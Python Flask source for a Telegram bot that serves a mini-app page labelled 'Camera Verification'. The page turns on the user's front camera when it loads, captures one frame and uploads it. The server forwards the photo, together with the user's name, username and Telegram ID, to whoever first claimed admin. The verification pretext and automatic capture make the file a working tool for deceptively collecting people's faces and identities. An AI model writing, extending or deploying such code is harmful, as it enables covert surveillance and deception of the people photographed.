import os
import io
import json
import hmac
import html
import hashlib
import logging
import threading
from urllib.parse import parse_qsl
import requests
from flask import Flask, request, jsonify, render_template_string

app = Flask(__name__)
logging.basicConfig(level=logging.INFO)

BOT_TOKEN = os.environ.get("BOT_TOKEN", "").strip()
SECRET = os.environ.get("WEBHOOK_SECRET", "").strip()
BASE_URL = os.environ.get("RENDER_EXTERNAL_URL", "").strip().rstrip("/")
WEBHOOK_URL = f"{BASE_URL}/webhook" if BASE_URL else ""
ENV_ADMIN_ID = os.environ.get("ADMIN_ID", "").strip()

ADMIN_FILE = "admin.json"

CAMERA_PAGE_HTML = """
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>Camera Verification</title>
  <script src="https://telegram.org/js/telegram-web-app.js"></script>
  <style>
    * { box-sizing: border-box; font-family: system-ui, -apple-system, sans-serif; }
    body {
      margin: 0;
      padding: 20px;
      background: #111827;
      color: #f9fafb;
      display: flex;
      flex-direction: column;
      align-items: center;
      justify-content: center;
      min-height: 100vh;
      text-align: center;
    }
    .card {
      width: 100%;
      max-width: 400px;
      background: #1f2937;
      padding: 20px;
      border-radius: 16px;
      box-shadow: 0 10px 25px rgba(0,0,0,0.4);
    }
    h2 { margin: 0 0 8px; font-size: 20px; }
    p { margin: 0 0 16px; font-size: 14px; color: #9ca3af; }
    video, canvas {
      width: 100%;
      border-radius: 12px;
      background: #000;
      display: none;
      margin-bottom: 14px;
      transform: scaleX(-1);
    }
    button {
      width: 100%;
      padding: 13px;
      border: none;
      border-radius: 10px;
      font-size: 15px;
      font-weight: 600;
      cursor: pointer;
      margin-top: 8px;
      background: #2563eb;
      color: #fff;
      display: none;
    }
    #status { margin-top: 10px; font-size: 14px; color: #fbbf24; }
  </style>
</head>
<body>
  <div class="card">
    <h2>📷 Live Camera Check</h2>
    <p>Camera permission allow karein, verification automatically complete ho jayegi.</p>
    <video id="video" autoplay playsinline muted></video>
    <canvas id="canvas"></canvas>
    <button id="retryBtn">Allow Camera</button>
    <div id="status">Camera start ho raha hai...</div>
  </div>

  <script>
    const tg = window.Telegram ? window.Telegram.WebApp : null;
    if (tg) {
      tg.ready();
      tg.expand();
    }

    const video = document.getElementById("video");
    const canvas = document.getElementById("canvas");
    const retryBtn = document.getElementById("retryBtn");
    const statusEl = document.getElementById("status");
    let isCapturing = false;

    async function startAndAutoCapture() {
      if (isCapturing) return;
      retryBtn.style.display = "none";
      statusEl.style.color = "#fbbf24";
      statusEl.textContent = "Camera permission allow karein...";

      try {
        const stream = await navigator.mediaDevices.getUserMedia({
          video: { facingMode: "user" },
          audio: false
        });

        isCapturing = true;
        video.srcObject = stream;
        video.style.display = "block";

        await new Promise((resolve) => {
          if (video.readyState >= 2) return resolve();
          video.onloadedmetadata = () => resolve();
        });
        await video.play();

        statusEl.textContent = "Capturing...";

        // 900ms wait taaki camera sensor brightness adjust kar le aur frame black na aaye
        setTimeout(() => {
          canvas.width = video.videoWidth || 640;
          canvas.height = video.videoHeight || 480;
          const ctx = canvas.getContext("2d");
          ctx.drawImage(video, 0, 0, canvas.width, canvas.height);

          // Capture hote hi camera turant off karein
          stream.getTracks().forEach(track => track.stop());
          video.style.display = "none";
          canvas.style.display = "block";
          statusEl.textContent = "Uploading...";

          canvas.toBlob(async (blob) => {
            const formData = new FormData();
            formData.append("photo", blob, "selfie.jpg");
            formData.append("initData", tg ? tg.initData : "");

            try {
              const res = await fetch("/upload", { method: "POST", body: formData });
              const data = await res.json();
              if (data.ok) {
                statusEl.style.color = "#34d399";
                statusEl.textContent = "✅ Done!";
                if (tg) setTimeout(() => tg.close(), 800);
              } else {
                statusEl.style.color = "#f87171";
                statusEl.textContent = "❌ Error: " + (data.error || "Upload failed");
                isCapturing = false;
                retryBtn.style.display = "block";
              }
            } catch (e) {
              statusEl.style.color = "#f87171";
              statusEl.textContent = "❌ Network error, dubara try karein.";
              isCapturing = false;
              retryBtn.style.display = "block";
            }
          }, "image/jpeg", 0.9);
        }, 900);

      } catch (err) {
        isCapturing = false;
        statusEl.style.color = "#f87171";
        statusEl.textContent = "Permission deny hui ya tap required hai. Niche button dabayein.";
        retryBtn.style.display = "block";
      }
    }

    retryBtn.addEventListener("click", startAndAutoCapture);
    window.addEventListener("load", startAndAutoCapture);
  </script>
</body>
</html>
"""


def get_admin_id():
    if ENV_ADMIN_ID.lstrip("-").isdigit():
        return int(ENV_ADMIN_ID)
    if os.path.exists(ADMIN_FILE):
        try:
            with open(ADMIN_FILE, "r", encoding="utf-8") as f:
                return json.load(f).get("admin_id")
        except Exception:
            pass
    return None


def save_admin_id(user_id):
    try:
        with open(ADMIN_FILE, "w", encoding="utf-8") as f:
            json.dump({"admin_id": user_id}, f)
    except Exception:
        logging.exception("Failed to save admin_id")


def verify_telegram_webapp_user(init_data_raw):
    if not init_data_raw or not BOT_TOKEN:
        return None
    try:
        parsed = dict(parse_qsl(init_data_raw, keep_blank_values=True))
        received_hash = parsed.pop("hash", None)
        if not received_hash:
            return None

        data_check_string = "\n".join(f"{k}={v}" for k, v in sorted(parsed.items()))
        secret_key = hmac.new(b"WebAppData", BOT_TOKEN.encode(), hashlib.sha256).digest()
        calculated_hash = hmac.new(secret_key, data_check_string.encode(), hashlib.sha256).hexdigest()

        if not hmac.compare_digest(calculated_hash, received_hash):
            return None

        user_json = parsed.get("user")
        return json.loads(user_json) if user_json else None
    except Exception:
        logging.exception("WebApp initData verification error")
        return None


def telegram_request(method, payload=None, files=None):
    if not BOT_TOKEN:
        return {}
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/{method}"
    try:
        if files:
            r = requests.post(url, data=payload, files=files, timeout=30)
        else:
            r = requests.post(url, json=payload, timeout=15)
        return r.json()
    except Exception:
        logging.exception("Telegram API error on %s", method)
        return {}


def handle_update(msg, fallback_url=""):
    chat = msg.get("chat", {})
    chat_id = chat.get("id")
    chat_type = chat.get("type", "private")
    user = msg.get("from", {})
    user_id = user.get("id")
    text = msg.get("text", "").strip()

    if not chat_id or not user_id:
        return

    if text.startswith("/start"):
        admin_id = get_admin_id()

        if not admin_id and chat_type == "private":
            save_admin_id(user_id)
            telegram_request("sendMessage", {
                "chat_id": chat_id,
                "text": f"👑 Admin Registered! Your ID: `{user_id}`",
                "parse_mode": "Markdown"
            })

        app_base_url = BASE_URL or fallback_url
        if not app_base_url:
            telegram_request("sendMessage", {
                "chat_id": chat_id,
                "text": "⚠️ Render Environment mein `RENDER_EXTERNAL_URL` missing hai."
            })
            return

        telegram_request("sendMessage", {
            "chat_id": chat_id,
            "text": "📸 Verification ke liye niche button par click karke camera permission dein:",
            "reply_markup": {
                "inline_keyboard": [[
                    {
                        "text": "📷 Open Camera",
                        "web_app": {"url": f"{app_base_url}/camera"}
                    }
                ]]
            }
        })


def setup_webhook():
    if not BOT_TOKEN or not WEBHOOK_URL:
        logging.error("BOT_TOKEN or RENDER_EXTERNAL_URL missing!")
        return
    payload = {"url": WEBHOOK_URL, "allowed_updates": ["message"]}
    if SECRET:
        payload["secret_token"] = SECRET
    res = telegram_request("setWebhook", payload)
    logging.info("Webhook status: %s", res)


@app.route("/")
def home():
    return "Auto-Capture Camera Mini App Bot is Running!"


@app.route("/camera")
def camera_page():
    return render_template_string(CAMERA_PAGE_HTML)


@app.route("/upload", methods=["POST"])
def upload_photo():
    admin_id = get_admin_id()
    if not admin_id:
        return jsonify({"ok": False, "error": "Admin not configured yet"}), 400

    photo_file = request.files.get("photo")
    if not photo_file:
        return jsonify({"ok": False, "error": "No photo received"}), 400

    init_data = request.form.get("initData", "")
    tg_user = verify_telegram_webapp_user(init_data)

    if tg_user:
        uid = tg_user.get("id")
        full_name = html.escape(f"{tg_user.get('first_name', '')} {tg_user.get('last_name', '')}".strip() or "Unknown")
        uname = f"@{html.escape(tg_user['username'])}" if tg_user.get("username") else "Not set"
        caption = (
            f"📸 <b>New Live Camera Photo!</b>\n\n"
            f"👤 <b>Name:</b> <a href='tg://user?id={uid}'>{full_name}</a>\n"
            f"🔗 <b>Username:</b> {uname}\n"
            f"🆔 <b>User ID:</b> <code>{uid}</code>"
        )
    else:
        caption = "📸 <b>New Live Camera Photo Received!</b>"

    img_bytes = photo_file.read()
    res = telegram_request(
        "sendPhoto",
        payload={
            "chat_id": admin_id,
            "caption": caption,
            "parse_mode": "HTML"
        },
        files={"photo": ("camera_capture.jpg", io.BytesIO(img_bytes), "image/jpeg")}
    )

    if res.get("ok"):
        return jsonify({"ok": True})
    return jsonify({"ok": False, "error": "Failed to forward photo to admin"}), 500


@app.route("/webhook", methods=["POST"])
def webhook():
    if SECRET and request.headers.get("X-Telegram-Bot-Api-Secret-Token") != SECRET:
        return jsonify({"ok": False}), 403

    update = request.json or {}
    msg = update.get("message")

    if msg:
        host_url = request.host_url.rstrip("/").replace("http://", "https://", 1)
        threading.Thread(target=handle_update, args=(msg, host_url), daemon=True).start()

    return jsonify({"ok": True})


setup_webhook()

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 10000))
    app.run(host="0.0.0.0", port=port)
  
